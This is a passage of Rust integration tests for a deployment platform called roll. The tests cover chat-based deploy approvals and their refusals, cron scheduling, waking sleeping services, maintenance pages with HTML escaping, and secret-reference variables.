    assert_eq!(with("POST", bind.clone(), json!({"install": "chi_other", "channel": "C1"}), None).await.0, StatusCode::BAD_REQUEST, "an install that isn't theirs");
    let (st, t) = with("POST", bind, json!({"install": "chi_1", "channel": "C1"}), None).await;
    assert_eq!((st, t["kind"].as_str(), t["host"].as_str()), (StatusCode::CREATED, Some("chat"), Some("slack: Acme")), "{t}");
    // Ada deploys: it waits at ready, and the channel gets its card with Approve.
    let ada = roll_auth::SignedIn { user: "usr_ada".into(), handle: "ada".into(), admin: true, code_owner: None, session: "ses_1".into() };
    let (st, d) = with("POST", format!("{env}/deploys"), json!({}), Some(ada)).await;
    assert_eq!(st, StatusCode::ACCEPTED, "{d}");
    let dep = d["id"].as_str().unwrap().to_string();
    assert_eq!(settled(&w, &id, "production", &dep).await["status"], "ready");
    let mut card = None;
    for _ in 0..500 {
        card = chat.posted.lock().iter().enumerate().find(|(_, (_, _, c))| c.title.contains("waiting to go live")).map(|(i, c)| (format!("msg-{}", i + 1), c.clone()));
        if card.is_some() {
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    let (posted_as, (install, channel, card)) = card.expect("the waiting deployment's card");
    assert_eq!((install.as_str(), channel.as_str()), ("chi_1", "C1"));
    assert_eq!(card.buttons.iter().map(|b| b.label.as_str()).collect::<Vec<_>>(), ["Approve"], "{card:?}");
    let value = card.buttons[0].value.clone();
    let press_on = |value: &str, person: &str, install: &str| {
        let (apps, p) = (w.apps.clone(), ChatPress { value: value.into(), person: person.into(), install: install.into(), platform: "slack".into(), user: format!("U-{person}"), mention: format!("<@{person}>") });
        async move { apps.chat_press(p).await.expect("not worth another try") }
    };
    let press = |person: &str, install: &str| press_on(&value, person, install);
    let live = || async { call(&w.api, "GET", &env, None).await.1["active"]["id"].clone() };
    let before = live().await;
    // Its author's press is their own approval; someone who may not use roll apps signed in may
    // not from chat; someone who can't sign in any more is nobody; another install's press isn't
    // this card's. Each is told why, and nothing changes.
    let told = press("usr_ada", "chi_1").await.expect("told why");
    assert!(told.contains("someone else approves it"), "{told}");
    let told = press("usr_mallory", "chi_1").await.expect("told why");
    assert!(told.contains("roll's admins"), "{told}");
    let told = press("usr_gone", "chi_1").await.expect("told why");
    assert!(told.contains("can't sign in"), "{told}");
    let told = press("usr_keyed", "chi_1").await.expect("told why");
    assert!(told.contains("passkey"), "a press isn't the sign-in their company requires: {told}");
    assert!(press("usr_grace", "chi_2").await.expect("told why").contains("wasn't posted from here"));
    assert_eq!(live().await, before);
    assert!(chat.edited.lock().is_empty());
    // Grace's puts it live, approved by her, and the card says so and loses its button.
    assert_eq!(press("usr_grace", "chi_1").await, None);
    let (_, one) = call(&w.api, "GET", &format!("{env}/deploys/{dep}"), None).await;
    assert_eq!(one["approved_by"], json!(["usr_grace"]), "{one}");
    // The approval that makes the count puts it live as "Put live" does: a deployment of its own.
    for _ in 0..500 {
        if live().await != before {
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    assert_ne!(live().await, before, "it went live");
    let (message, edited) = chat.edited.lock().last().cloned().expect("the card was edited");
    assert_eq!(message, posted_as);
    assert_eq!((edited.buttons.len(), edited.decided), (0, Some(("<@usr_grace>".into(), "approved (1 of 1) and put live".into()))));
    assert!(press("usr_grace", "chi_1").await.expect("told").contains("already answered"));
    // Who pressed is in the trail with the chat user and install it came through, refusals too.
    let (_, trail) = call(&w.api, "GET", &format!("/v1/apps/services/{id}/activity"), None).await;
    let pressed: Vec<&Value> = trail.as_array().unwrap().iter().filter(|e| e["kind"] == "audit.chat.pressed").collect();
    assert!(pressed.iter().any(|e| e["data"]["actor"] == "usr_grace" && e["data"]["chat_user"] == "U-usr_grace" && e["data"]["install"] == "chi_1" && e["data"]["status"] == 200), "{trail}");
    assert!(pressed.iter().any(|e| e["data"]["actor"] == "usr_mallory" && e["data"]["status"] == 403), "{trail}");

    // Without approvals a build held at ready gets "Put live". Two are held, the older's card
    // left unanswered.
    assert_eq!(call(&w.api, "PUT", &env, Some(json!({"approvals": 0}))).await.0, StatusCode::OK);
    let mut held = Vec::new();
    for n in 1..=2 {
        let (st, d) = call(&w.api, "POST", &format!("{env}/deploys"), Some(json!({"no_traffic": true}))).await;
        assert_eq!(st, StatusCode::ACCEPTED, "{d}");
        let dep = d["id"].as_str().unwrap().to_string();
        assert_eq!(settled(&w, &id, "production", &dep).await["status"], "ready");
        let mut button = None;
        for _ in 0..500 {
            button = chat.posted.lock().iter().flat_map(|(_, _, c)| c.buttons.clone()).filter(|b| b.label == "Put live").nth(n - 1).map(|b| b.value);
            if button.is_some() {
                break;
            }
            tokio::time::sleep(Duration::from_millis(10)).await;
        }
        held.push((dep, button.expect("its card, with Put live")));
    }
    let of = |dep: &str| {
        let (api, path, dep) = (w.api.clone(), format!("{env}/deploys"), dep.to_string());
        async move { call(&api, "GET", &path, None).await.1.as_array().unwrap().iter().filter(|d| d["rollback_of"] == dep.as_str()).map(|d| d["id"].as_str().unwrap().to_string()).collect::<Vec<_>>() }
    };
    // Two presses at once on the newer one's card: one puts it live, as one deployment; the
    // other is told, and changes nothing.
    let (older, newer) = (&held[0], &held[1]);
    let (a, b) = tokio::join!(press_on(&newer.1, "usr_grace", "chi_1"), press_on(&newer.1, "usr_ada", "chi_1"));
    assert_eq!([&a, &b].iter().filter(|said| said.is_none()).count(), 1, "one press acts: {a:?} {b:?}");
    // The other never called: the card was taken (or answered) before it could.
    let other = a.or(b).unwrap_or_default();
    assert!(other.contains("Another press") || other.contains("already answered"), "{other}");
    let put = of(&newer.0).await;
    assert_eq!(put.len(), 1, "one deployment for two presses: {put:?}");
    assert_eq!(settled(&w, &id, "production", &put[0]).await["status"], "active");
    assert!(press_on(&newer.1, "usr_grace", "chi_1").await.expect("told").contains("already answered"));
    // The older build's card, found now: something newer went live since, so it puts nothing back.
    let told = press_on(&older.1, "usr_grace", "chi_1").await.expect("told why");
    assert!(told.contains("newer deployment"), "{told}");
    assert!(of(&older.0).await.is_empty(), "nothing was deployed for the stale card");
    assert_eq!(live().await, put[0].as_str());
}

/// A status badge (Netlify's): off, a 404; on, an SVG saying the environment is live, cached a
/// minute; the environment says where it is.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_status_badge_says_what_deploys_stand_at() {
    let w = world().await;
    let (svc, _) = image_service(&w, "web", json!({"port": 80})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let path = format!("/_roll/badge/{id}/production.svg");
    let get = || {
        let public = w.public.clone();
        let path = path.clone();
        async move {
            let r = public.oneshot(Request::builder().uri(path).body(Body::empty()).unwrap()).await.unwrap();
            let (st, h) = (r.status(), r.headers().clone());
            (st, h, String::from_utf8(r.into_body().collect().await.unwrap().to_bytes().to_vec()).unwrap())
        }
    };
    assert_eq!(get().await.0, StatusCode::NOT_FOUND, "off by default");
    let (_, e) = call(&w.api, "PUT", &format!("/v1/apps/services/{id}/environments/production"), Some(json!({"badge": true}))).await;
    assert!(e["badge_url"].as_str().is_some_and(|u| u.ends_with(&path) && u.starts_with(svc["environments"][0]["url"].as_str().unwrap())), "on its public name: {e}");
    let (st, h, svg) = get().await;
    assert_eq!((st, h["content-type"].to_str().unwrap()), (StatusCode::OK, "image/svg+xml; charset=utf-8"));
    assert!(svg.starts_with("<svg"), "{svg}");
}

/// A build whose inputs were built before in the project is skipped (Railway's skipped builds):
/// a second service from the same repository runs the first's image, and a changed build
/// variable builds again.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn the_same_inputs_are_built_once() {
    let w = world().await;
    let builds = || w.fake.counts.builds.load(Ordering::SeqCst);
    let make = |name: &'static str| {
        let api = w.api.clone();
        let project = w.project.clone();
        async move { call(&api, "POST", "/v1/apps/services", Some(json!({ "project": project, "name": name, "source": {"kind": "repo", "repo": "acme/site"} }))).await.1 }
    };
    let web = make("web").await;
    let d1 = settled(&w, web["id"].as_str().unwrap(), "production", web["environments"][0]["latest"]["id"].as_str().unwrap()).await;
    let after_first = builds();
    let worker = make("worker").await;
    let wid = worker["id"].as_str().unwrap().to_string();
    let d2 = settled(&w, &wid, "production", worker["environments"][0]["latest"]["id"].as_str().unwrap()).await;
    assert_eq!((builds(), d2["image"].clone()), (after_first, d1["image"].clone()), "the same source and settings: no build, the same image");
    call(&w.api, "PATCH", &format!("/v1/apps/services/{wid}/environments/production/variables"), Some(json!({"set": {"NEXT_PUBLIC_API": "https://api.example.com"}}))).await;
    let (_, d) = call(&w.api, "POST", &format!("/v1/apps/services/{wid}/environments/production/deploys"), Some(json!({}))).await;
    settled(&w, &wid, "production", d["id"].as_str().unwrap()).await;
    assert_eq!(builds(), after_first + 1, "a build variable changed: built again");
}

/// A cron service runs when its schedule comes round, and a run still going when the next is
/// due makes that one skipped, not a second copy; paused or unscheduled, it runs only what's asked.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn cron_fires_on_its_schedule_and_skips_while_the_last_run_goes() {
    let w = world().await;
    // No exit: each run keeps going.
    let (_, cron) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "every-minute", "source": {"kind": "image", "image": "busybox"}, "run": {"type": "cron", "schedule": "* * * * *"} }))).await;
    let cid = cron["id"].as_str().unwrap().to_string();
    assert_eq!(settled(&w, &cid, "production", cron["environments"][0]["latest"]["id"].as_str().unwrap()).await["status"], "active");
    let runs = format!("/v1/apps/services/{cid}/environments/production/runs");
    // An hour from now, half a minute past a minute (so each pass's due time is fixed): the
    // reaper's own passes, at the real time, find nothing due.
    let t = (code_sql::now_ms() / 60_000 + 60) * 60_000 + 30_000;
    w.apps.cron_pass(t).await;
    assert_eq!(call(&w.api, "GET", &runs, None).await.1, json!([]), "the first pass only starts the clock");
    w.apps.cron_pass(t + 61_000).await;
    let first = get_until(&w.api, &runs, |r| r[0]["status"] == "running").await;
    assert_eq!(first.as_array().unwrap().len(), 1, "{first}");
    w.apps.cron_pass(t + 122_000).await;
    let both = get_until(&w.api, &runs, |r| r.as_array().is_some_and(|a| a.len() == 2)).await;
    assert_eq!((both[0]["status"].as_str(), both[1]["status"].as_str()), (Some("skipped"), Some("running")), "{both}");
    w.apps.cron_pass(t + 122_500).await;
    assert_eq!(call(&w.api, "GET", &runs, None).await.1.as_array().unwrap().len(), 2, "once per due time");
    // Paused with it going: it stops; nothing runs while paused, and what fell due isn't made up
    // when it's resumed.
    let env = format!("/v1/apps/services/{cid}/environments/production");
    call(&w.api, "PUT", &env, Some(json!({ "paused": true }))).await;
    let ended = get_until(&w.api, &runs, |r| r[1]["status"] != "running").await;
    assert_eq!(ended[1]["status"], "canceled", "{ended}");
    for m in 3..=12 {
        w.apps.cron_pass(t + m * 60_000).await;
    }
    assert_eq!(call(&w.api, "GET", &runs, None).await.1.as_array().unwrap().len(), 2, "nothing runs while paused");
    call(&w.api, "PUT", &env, Some(json!({ "paused": false }))).await;
    w.apps.cron_pass(t + 12 * 60_000 + 1_000).await;
    w.apps.cron_pass(t + 13 * 60_000).await;
    let one = get_until(&w.api, &runs, |r| r[0]["status"] == "running").await;
    assert_eq!(one.as_array().unwrap().len(), 3, "the next one, not the ten it missed: {one}");
    // Its schedules turned off (`scheduled: false`, roll previews' pv- ones): what falls due is
    // skipped without a row (one is going: on its schedule that's a skipped run), while a run
    // asked for still goes.
    let (st, e) = call(&w.api, "PUT", &env, Some(json!({ "scheduled": false }))).await;
    assert_eq!((st, &e["scheduled"]), (StatusCode::OK, &json!(false)), "{e}");
    for m in 14..=16 {
        w.apps.cron_pass(t + m * 60_000).await;
    }
    assert_eq!(call(&w.api, "GET", &runs, None).await.1.as_array().unwrap().len(), 3, "nothing on its schedule");
    assert_eq!(call(&w.api, "POST", &runs, Some(json!({}))).await.0, StatusCode::ACCEPTED, "a run asked for still goes");
    let (_, e) = call(&w.api, "PUT", &env, Some(json!({ "scheduled": true }))).await;
    assert!(e.get("scheduled").is_none(), "{e}");
}


/// The project's other services reach a sleeping service: a caller waiting at a stopped
/// instance starts it, one at a frozen instance resumes it, and while they're connected it
/// stays awake though rolld sees no request.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_private_caller_wakes_a_sleeping_service_and_keeps_it_awake() {
    let w = world().await;
    let (svc, _) = image_service(&w, "internal", json!({"port": 80, "public": false})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let base = format!("/v1/apps/services/{id}/environments/production");
    let state = || async { call(&w.api, "GET", &base, None).await.1["state"].as_str().unwrap_or("").to_string() };
    let (logs, logkey) = (&w.apps.logs, format!("env:{id}/production"));
    let logkey = &logkey;
    let until = |want: &'static str| async move {
        for _ in 0..100 {
            if state().await == want {
                return;
            }
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
        let log: Vec<String> = logs.follow(logkey, 30).0.into_iter().map(|l| l.text).collect();
        panic!("never {want}: {} {log:?}", state().await);
    };
    // Live in the store a moment before the environment has it.
    until("stopped").await;
    for _ in 0..100 {
        if !w.fake.instances(&id).is_empty() {
            break;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    let name = w.fake.instances(&id)[0].0.clone();
    let live = w.apps.live(&id, "production");
    // A caller connects while it's asleep.
    w.fake.connect(&name);
    until("running").await;
    // Connected: in use, however long since rolld's last request. Checked in its last two idle
    // seconds before it would freeze (29 s of its 30), as the check runs every second there; a
    // jump past 30 would let the reaper's own tick freeze it first.
    w.fake.set_private(&name, 1);
    live.backdate(Duration::from_secs(29));
    live.answer_private(true).await;
    live.tick().await;
    assert_eq!(state().await, "running");
    // Gone: it sleeps, frozen; the next caller thaws it.
    w.fake.set_private(&name, 0);
    live.backdate(Duration::from_secs(31));
    live.tick().await;
    assert_eq!(state().await, "suspended");
    let resumes = Fake::count(&w.fake.counts.resumes);
    w.fake.connect(&name);
    until("running").await;
    assert_eq!(Fake::count(&w.fake.counts.resumes), resumes + 1, "resumed, not started again");
    // Crashed (its waker armed again by the stop): a caller still wakes it.
    w.fake.crash(&name);
    live.tick().await;
    assert_eq!(state().await, "crashed");
    w.fake.connect(&name);
    until("running").await;
}


/// In maintenance an environment's public names answer roll's page with the message (as text)
/// and nothing wakes; a deployment's own URL still answers, and turning it off serves again. A
/// request past `timeout_s` is a 504.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn maintenance_answers_roll_page_and_wakes_nothing() {
    let w = world().await;
    let (svc, d) = image_service(&w, "shop", json!({"port": 80, "timeout_s": 1})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    assert_eq!(call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(json!({"run": {"timeout_s": 3601}}))).await.0, StatusCode::BAD_REQUEST);
    let base = format!("/v1/apps/services/{id}/environments/production");
    let h = host(&call(&w.api, "GET", &base, None).await.1["url"]);
    let (st, env) = call(&w.api, "PUT", &base, Some(json!({"maintenance": {"message": "<b>Back at 5</b>"}}))).await;
    assert_eq!((st, &env["maintenance"]), (StatusCode::OK, &json!({"message": "<b>Back at 5</b>"})), "{env}");
    let starts = Fake::count(&w.fake.counts.starts);
    let resp = w.public.clone().oneshot(Request::builder().uri("/").header("host", h.as_str()).body(Body::empty()).unwrap()).await.unwrap();
    assert_eq!((resp.status(), resp.headers()["retry-after"].to_str().unwrap()), (StatusCode::SERVICE_UNAVAILABLE, "30"));
    let page = String::from_utf8(resp.into_body().collect().await.unwrap().to_bytes().to_vec()).unwrap();
    assert!(page.contains("&lt;b&gt;Back at 5&lt;/b&gt;") && !page.contains("<b>Back"), "the message is text: {page}");
    assert_eq!(Fake::count(&w.fake.counts.starts), starts, "nothing woke");
    let own = format!("{}--{h}", d["id"].as_str().unwrap().trim_start_matches("dep_"));
    assert_eq!(visit(&w, &own, "/").await.0, StatusCode::OK, "a deployment's own URL answers");
    assert_eq!(call(&w.api, "PUT", &base, Some(json!({"maintenance": {"message": "x".repeat(501)}}))).await.0, StatusCode::BAD_REQUEST);
    // Its own pages (Heroku's) take the place of roll's, with the same status and Retry-After.
    let get = |path: &str| {
        let (public, req) = (w.public.clone(), Request::builder().uri(path).header("host", h.as_str()).body(Body::empty()).unwrap());
        async move {
            let r = public.oneshot(req).await.unwrap();
            let (st, retry) = (r.status(), r.headers().get("retry-after").map(|v| v.to_str().unwrap().to_string()));
            (st, retry, String::from_utf8(r.into_body().collect().await.unwrap().to_bytes().to_vec()).unwrap())
        }
    };
    for bad in [json!({"pages": {"error": "x".repeat(64 * 1024 + 1)}}), json!({"pages": {"other": "<p>x</p>"}}), json!({"pages": {"error": ""}})] {
        assert_eq!(call(&w.api, "PUT", &base, Some(bad)).await.0, StatusCode::BAD_REQUEST);
    }
    let (st, env) = call(&w.api, "PUT", &base, Some(json!({"pages": {"maintenance": "<h1>ours</h1>", "error": "<h1>oops</h1>"}}))).await;
    assert_eq!((st, &env["pages"]), (StatusCode::OK, &json!({"maintenance": "<h1>ours</h1>", "error": "<h1>oops</h1>"})), "{env}");
    assert_eq!(get("/").await, (StatusCode::SERVICE_UNAVAILABLE, Some("30".into()), "<h1>ours</h1>".into()));
    let (_, env) = call(&w.api, "PUT", &base, Some(json!({"maintenance": false}))).await;
    assert_eq!(env["maintenance"], Value::Null);
    assert_eq!(visit(&w, &h, "/").await.0, StatusCode::OK);
    // A request past `timeout_s` is roll's 504, their error page here, within the timeout; one
    // answered in time is the app's.
    assert_eq!(get("/sleep/100").await.0, StatusCode::OK);
    let began = std::time::Instant::now();
    assert_eq!(get("/sleep/1500").await, (StatusCode::GATEWAY_TIMEOUT, None, "<h1>oops</h1>".into()));
    assert!(began.elapsed() < Duration::from_millis(1400), "{:?}", began.elapsed());
    let (_, env) = call(&w.api, "PUT", &base, Some(json!({"pages": {"error": null, "maintenance": null}}))).await;
    assert!(env.get("pages").is_none(), "back to roll's: {env}");
}

/// A variable that's a `roll://` reference is bound to whoever sets it (roll secrets' maker
/// references: refused unless they may reveal it), its own environment's as a runtime read when
/// they may deploy there, and read as them at each deploy, sealed; a project's is refused, and
/// one that doesn't resolve fails the deploy. One of its own environment's kept before makers
/// were is bound to the person the audit log names; any other reads as the service, with a
/// notice, for the window only.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_roll_reference_variable_reads_its_environments_secret() {
    struct Refs;
    #[async_trait]
    impl apps_control::integrations::SecretSource for Refs {
        fn name(&self) -> &'static str {
            "fake"
        }
        async fn resolve(&self, _: &str, _: &str, _: &str) -> anyhow::Result<Vec<apps_control::integrations::SecretVar>> {
            Ok(Vec::new())
        }
        async fn resolve_ref(&self, _: &str, env: &str, service: &str, reference: &str) -> anyhow::Result<String> {
            assert!(service.starts_with("svc_") && env == "production");
            match reference {
                "roll://production/db/URL" => Ok("postgres://from-secrets".into()),
                r => anyhow::bail!("no such key: {r}"),
            }
        }
        async fn bind_ref(&self, _: apps_control::integrations::Asker<'_>, _: &str, service: &str, reference: &str) -> anyhow::Result<String> {
            assert!(service.starts_with("svc_"));
            match reference {
                "roll://staging/API" => Ok("usr_ada".into()),
                r => anyhow::bail!("you may not reveal {r}"),
            }
        }
        // The operator may deploy anywhere: its own environment's is a runtime read.
        async fn bind_ref_runtime(&self, _: apps_control::integrations::Asker<'_>, _: &str, _: &str, reference: &str, env: &str) -> anyhow::Result<String> {
            match reference.starts_with(&format!("roll://{env}/")) {
                true => Ok(format!("operator@runtime:{env}")),
                false => self.bind_ref(apps_control::integrations::Asker::default(), "", "svc_", reference).await,
            }
        }
        async fn bind_ref_person(&self, user: &str, _: &str, _: &str, _: &str, env: &str) -> anyhow::Result<String> {
            Ok(format!("{user}@runtime:{env}"))
        }
        async fn resolve_as(&self, project: &str, env: &str, service: &str, reference: &str, maker: &str) -> anyhow::Result<String> {
            assert_eq!(env, "production");
            if maker.ends_with("@runtime:production") {
                return self.resolve_ref(project, env, service, reference).await;
            }
            assert_eq!((reference, maker), ("roll://staging/API", "usr_ada"));
            Ok("https://staging-api".into())
        }
        async fn digest_as(&self, _: &str, _: &str, _: &str, _: &str, _: &str) -> anyhow::Result<String> {
            Ok(format!("v{}", STAGING.load(Ordering::SeqCst)))
        }
    }
    // The version of staging's folder the bound reference reads.
    static STAGING: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(1);
    let w = world_full(|_| {}, false, |d| d.secrets = Arc::new(Refs)).await;
    let (svc, _) = image_service(&w, "api", json!({"port": 80})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let base = format!("/v1/apps/services/{id}/environments/production");
    let vars_path = format!("{base}/variables");
    let set = |vars: Value| call(&w.api, "PATCH", &vars_path, Some(json!({ "set": vars })));
    assert_eq!(set(json!({"X": "roll://staging/KEY"})).await.0, StatusCode::FORBIDDEN, "another environment's its setter may not reveal");
    assert_eq!(set(json!({"X": "roll://acme@production/KEY"})).await.0, StatusCode::BAD_REQUEST, "a project's");
    assert_eq!(set(json!({"X": " roll://staging/KEY"})).await.0, StatusCode::BAD_REQUEST, "read as a reference once trimmed: written exactly or refused");
    assert_eq!(set(json!({"X": "ROLL://production/db/URL"})).await.0, StatusCode::BAD_REQUEST, "or lowercased");
    assert_eq!(set(json!({"X": "roll://production/services/svc_other/KEY"})).await.0, StatusCode::BAD_REQUEST, "another service's own folder");
    assert!(set(json!({"DATABASE_URL": "roll://production/db/URL", "STAGING_API": "roll://staging/API", "FAKE_ECHO": "DATABASE_URL,STAGING_API"})).await.0.is_success());
    let (_, d) = call(&w.api, "POST", &format!("{base}/redeploy"), Some(json!({}))).await;
    let d = settled(&w, &id, "production", d["id"].as_str().unwrap()).await;
    assert_eq!(d["status"], "active", "{d}");
    let (_, body) = visit_deployment(&w, &host(&svc["environments"][0]["url"]), d["id"].as_str().unwrap()).await;
    assert_eq!((&body["vars"]["DATABASE_URL"], &body["vars"]["STAGING_API"]), (&json!("postgres://from-secrets"), &json!("https://staging-api")), "{body}");
    // A change in the bound reference's folder reads as needing a deploy.
    assert_eq!(call(&w.api, "GET", &base, None).await.1["needs_deploy"], false);
    STAGING.store(2, Ordering::SeqCst);
    assert_eq!(call(&w.api, "GET", &base, None).await.1["needs_deploy"], true, "staging's folder moved");
    let (_, vars) = call(&w.api, "GET", &format!("{base}/variables"), None).await;
    assert!(!vars.to_string().contains("postgres://from-secrets"), "never shown: {vars}");
    // A rollback across a changed reference puts its maker back with it (roll's own, asking as
    // nobody): read as them again, never as the service, and nothing to re-save.
    let d1 = d["id"].as_str().unwrap().to_string();
    assert!(set(json!({"DATABASE_URL": "plain"})).await.0.is_success());
    let (_, d2) = call(&w.api, "POST", &format!("{base}/redeploy"), Some(json!({}))).await;
    assert_eq!(settled(&w, &id, "production", d2["id"].as_str().unwrap()).await["status"], "active");
    let back = w.apps.rollback(&id, "production", &d1, Some("usr_bob".into()), false, false, None).await.unwrap();
    assert_eq!(settled(&w, &id, "production", &back.id).await["status"], "active");
    assert_eq!(w.apps.store.variable_makers(&id, "production").unwrap().get("DATABASE_URL").map(String::as_str), Some("operator@runtime:production"));
    assert!(call(&w.api, "GET", &base, None).await.1["notices"].is_null(), "nothing to re-save");
    // One that doesn't resolve: the deploy fails, saying which.
    let (st, r) = set(json!({"OTHER": "roll://production/missing"})).await;
    assert!(st.is_success(), "{st} {r}");
    let (st, d) = call(&w.api, "POST", &format!("{base}/redeploy"), Some(json!({}))).await;
    let failed = if st.is_success() { settled(&w, &id, "production", d["id"].as_str().unwrap()).await.to_string() } else { d.to_string() };
    assert!(failed.contains("OTHER") && failed.contains("didn't resolve"), "{failed}");

    // Kept before makers were: one a person set (by the audit log) is bound to them at the next
    // deploy; the other still reads as the service, and the environment says to save it again.
    assert!(set(json!({"OTHER": "plain"})).await.0.is_success());
    w.apps.audited([apps_control::Audit::service("variables", &id, "production", Some("usr_ada".into()), json!({ "set": ["MINE"] }))], |s| s.commit_audit()).await.unwrap();
    let kept = std::collections::BTreeMap::from([("MINE".to_string(), "roll://production/db/URL".to_string()), ("OLD".to_string(), "roll://production/db/URL".to_string())]);
    w.apps.store.change_variables(&id, "production", &kept, &[], &Default::default()).unwrap();
    let (_, d) = call(&w.api, "POST", &format!("{base}/redeploy"), Some(json!({}))).await;
    assert_eq!(settled(&w, &id, "production", d["id"].as_str().unwrap()).await["status"], "active");
    let notices = call(&w.api, "GET", &base, None).await.1["notices"].clone();
    assert!(notices.as_array().is_some_and(|n| n.len() == 1 && n[0].as_str().unwrap().starts_with("OLD (roll://production/db/URL): re-save this reference to keep it working")), "{notices}");
    // Roll's binding is in the audit trail as roll's (no actor), naming the variable and the person.
    let trail = call(&w.api, "GET", &format!("/v1/apps/services/{id}/activity"), None).await.1;
    assert!(trail.as_array().unwrap().iter().any(|e| e["kind"] == "audit.variables.bound" && e["data"]["variable"] == "MINE" && e["data"]["person"] == "usr_ada" && e["data"]["actor"].is_null()), "{trail}");
}

/// roll secrets as the env store, roll apps' side: a deploy asks to move the environment's
/// variables into the service's folder; where that needs approval it waits on the change request
/// with roll apps' copies in use; once applied they're read from the folder, a deploy resolving
/// from it confirms the move and drops roll apps' copies, and a plain variable set after that
/// goes to the folder.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn variables_move_into_the_services_folder_and_a_deploy_from_it_drops_roll_apps_copies() {
    use apps_control::integrations::{FolderVar, FolderWrite, RequestState, SecretVar};
    struct Folder;
    static KEYS: Mutex<Vec<(String, String, bool)>> = Mutex::new(Vec::new());
    static ASKED: Mutex<Vec<(String, String, bool)>> = Mutex::new(Vec::new());
    static APPROVED: std::sync::atomic::AtomicBool = std::sync::atomic::AtomicBool::new(false);
    #[async_trait]
    impl apps_control::integrations::SecretSource for Folder {
        fn name(&self) -> &'static str {
            "fake"
        }
        async fn resolve(&self, _: &str, _: &str, _: &str) -> anyhow::Result<Vec<SecretVar>> {
            Ok(KEYS.lock().iter().map(|(name, value, sensitive)| SecretVar { name: name.clone(), value: value.clone(), link: None, sensitive: *sensitive, plain: false, binding: None, folder: true }).collect())
        }
        async fn folder_available(&self, _: &str, _: &str, _: &str) -> bool {
            true
        }
        // Production is protected: the first write opens a request, which is applied by hand.
        async fn write_folder(&self, _: apps_control::integrations::Asker<'_>, _: &str, _: &str, _: &str, set: Vec<FolderVar>, _: Vec<String>, _: bool, _: &str) -> anyhow::Result<FolderWrite> {
            let set = set.into_iter().map(|v| (v.name, v.value, v.sensitive));
            if ASKED.lock().is_empty() && KEYS.lock().is_empty() {
                ASKED.lock().extend(set);
                return Ok(FolderWrite::Requested { id: "req_1".into() });
            }
            KEYS.lock().extend(set);
            Ok(FolderWrite::Applied { seq: 2 })
        }
        async fn folder_request(&self, _: &str, _: &str, id: &str) -> anyhow::Result<RequestState> {
            assert_eq!(id, "req_1");
            if !APPROVED.load(std::sync::atomic::Ordering::SeqCst) {
                return Ok(RequestState::Open);
            }
            KEYS.lock().extend(ASKED.lock().drain(..));
            Ok(RequestState::Applied)
        }
    }
    let w = world_full(|_| {}, false, |d| d.secrets = Arc::new(Folder)).await;
    let (svc, _) = image_service(&w, "api", json!({"port": 80})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let base = format!("/v1/apps/services/{id}/environments/production");
    let vars = format!("{base}/variables");
    call(&w.api, "PATCH", &vars, Some(json!({"set": {"LOG_LEVEL": "debug", "API_KEY": "fake-key", "GREETING": "${{ LOG_LEVEL }}"}, "seal": ["API_KEY"]}))).await;
    let source = |l: &Value, n: &str| l["vars"].as_array().unwrap().iter().find(|v| v["name"] == n).map(|v| (v["source"].as_str().unwrap().to_string(), v["path"].as_str().map(str::to_string)));
    let deploy = || async {
        let (st, d) = call(&w.api, "POST", &format!("{base}/redeploy"), Some(json!({}))).await;
        assert_eq!(st, StatusCode::ACCEPTED, "{d}");
        assert_eq!(settled(&w, &id, "production", d["id"].as_str().unwrap()).await["status"], "active");
        d
    };

    // Asked: a request, and roll apps' copies stay in use.
    let d = deploy().await;
    assert_eq!(d["variables_move"]["state"], "requested", "{d}");
    assert_eq!(*ASKED.lock(), [("API_KEY".to_string(), "fake-key".to_string(), true), ("LOG_LEVEL".to_string(), "debug".to_string(), false)]);
    let (_, l) = call(&w.api, "GET", &vars, None).await;
    assert_eq!((l["store"]["state"].as_str(), l["store"]["request"].as_str()), (Some("requested"), Some("req_1")), "{l}");
    assert_eq!(source(&l, "LOG_LEVEL"), Some(("service".into(), None)), "{l}");
    // Still open: asked again by the next deploy, nothing changes.
    assert_eq!(deploy().await["variables_move"]["state"], "requested");

    // Applied: read from the folder; that deploy resolved from it, so roll apps' copies are gone.
    APPROVED.store(true, std::sync::atomic::Ordering::SeqCst);
    let d = deploy().await;
    assert_eq!(d["variables_move"]["state"], "moved", "{d}");
    let (_, l) = call(&w.api, "GET", &vars, None).await;
    assert_eq!(l["store"]["state"], "folder", "{l}");
    let folder = format!("/services/{id}");
    assert_eq!(source(&l, "LOG_LEVEL"), Some(("secret".into(), Some(folder.clone()))), "{l}");
    assert_eq!(source(&l, "GREETING"), Some(("reference".into(), None)), "the reference stays roll apps': {l}");
    assert!(l["vars"].as_array().unwrap().iter().any(|v| v["name"] == "API_KEY" && v["sealed"] == true), "{l}");
    // Its pending changes name the moved ones as gone from roll apps (names only).
    assert!(!call(&w.api, "GET", &format!("{base}/pending"), None).await.1.to_string().contains("fake-key"));

    // A plain variable set now goes to the folder; a reference still stays roll apps'.
    let (st, l) = call(&w.api, "PATCH", &vars, Some(json!({"set": {"REGION": "eu", "WHERE": "${{ REGION }}"}}))).await;
    assert_eq!(st, StatusCode::OK, "{l}");
    assert!(KEYS.lock().iter().any(|(k, v, _)| k == "REGION" && v == "eu"));
    assert!(!KEYS.lock().iter().any(|(k, _, _)| k == "WHERE"));
    assert_eq!(source(&l, "REGION"), Some(("secret".into(), Some(folder))), "{l}");
}

/// A MySQL template's credentials moved into its folder are still what links and references to
